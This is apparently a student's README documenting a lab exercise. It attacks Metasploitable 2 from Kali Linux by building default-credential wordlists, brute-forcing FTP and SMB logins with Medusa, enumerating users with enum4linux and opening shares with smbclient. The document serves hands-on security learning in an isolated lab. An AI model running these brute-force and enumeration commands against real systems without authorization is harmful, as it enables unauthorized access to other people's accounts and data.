# Learning Project: Kali Linux & Metasploitable 2
 
> ⚠️ **Educational disclaimer**
> This project is **purely educational** and was carried out entirely in an **isolated, controlled virtual lab** built specifically for learning.
> All targets are machines I own. Never run these techniques against systems you do not own or do not have **explicit written authorization** to test — doing so is illegal in most countries.
 
## 📌 Overview
 
This repository documents my hands-on practice while studying **cybersecurity and networking** with **Kali Linux** (attacker) and **Metasploitable 2** (intentionally vulnerable target).
 
The goal of this specific exercise was to gain administrator access to the vulnerable machine by targeting two services: **FTP** and **SMB**. The workflow follows a simple, classic path: enumerate users → build wordlists → test credentials → access the service.
 
## 🧪 Lab Environment
 
| Component   | Role      | Notes                                      |
| ----------- | --------- | ------------------------------------------ |
| Kali Linux  | Attacker  | Pentesting tools (enum4linux, Medusa, etc.) |
| Metasploitable 2 | Target | Deliberately vulnerable VM for training    |
| Network     | Isolated  | Host-only / internal virtual network       |
 
> Replace `ip` in the commands below with your target VM's address (e.g. `192.168.56.101`).
 
## 🛠️ Tools Used
 
- **enum4linux** — SMB/Samba enumeration (users, shares, policies)
- **Medusa** — parallel login brute-forcer
- **smbclient** — SMB client for listing and accessing shares
 
## 🚀 Methodology
 
### 1. Build the wordlists
 
A small list of common/default usernames (`msfadmin` is the default Metasploitable account):
 
```bash
echo -e "user\nmsfadmin\nservice\nroot\nadmin" > users.txt
```
 
A matching list of candidate passwords:
 
```bash
echo -e "msfadmin\nroot\nadmin\npassword\nservice" > pass.txt
```
 
### 2. FTP — credential testing with Medusa
 
```bash
medusa -h ip -U users.txt -P pass.txt -M ftp -t 2
```
 
| Flag | Meaning                                                        |
| ---- | ------------------------------------------------------------- |
| `-h` | Target host (IP address)                                      |
| `-U` | File containing the list of usernames                         |
| `-P` | File containing the list of passwords                         |
| `-M` | Module / protocol to use (here, `ftp`)                        |
| `-t` | Number of concurrent login attempts (parallel threads)       |

 
### 3. SMB — enumerate users with enum4linux
 
```bash
enum4linux -a ip | tee enum_output.txt
```
 
- `-a` runs all basic enumeration (users, shares, group membership, password policy).
- `tee` prints the output to the screen **and** saves it to `enum_output.txt` for later parsing.
 
Extract clean usernames from the saved output into a wordlist:
 
```bash
grep -oP '(user:\[\K[^]]+|Account: \K\S+)' enum_output.txt | sort -u > smb_users.txt
```
 
### 4. SMB — test credentials and access
 
Credential testing is the same idea as FTP, just changing the module:
 
```bash
medusa -h ip -U smb_users.txt -P pass.txt -M smbnt -t 2
```
 
Once valid credentials are found, list the available shares:
 
```bash
smbclient -L ip -U user
```
 
And connect to a specific share:
 
```bash
smbclient //ip/share_name -U user
```
 
 
---
 
*This repository is part of my cybersecurity coursework and is intended for educational use only.*
 
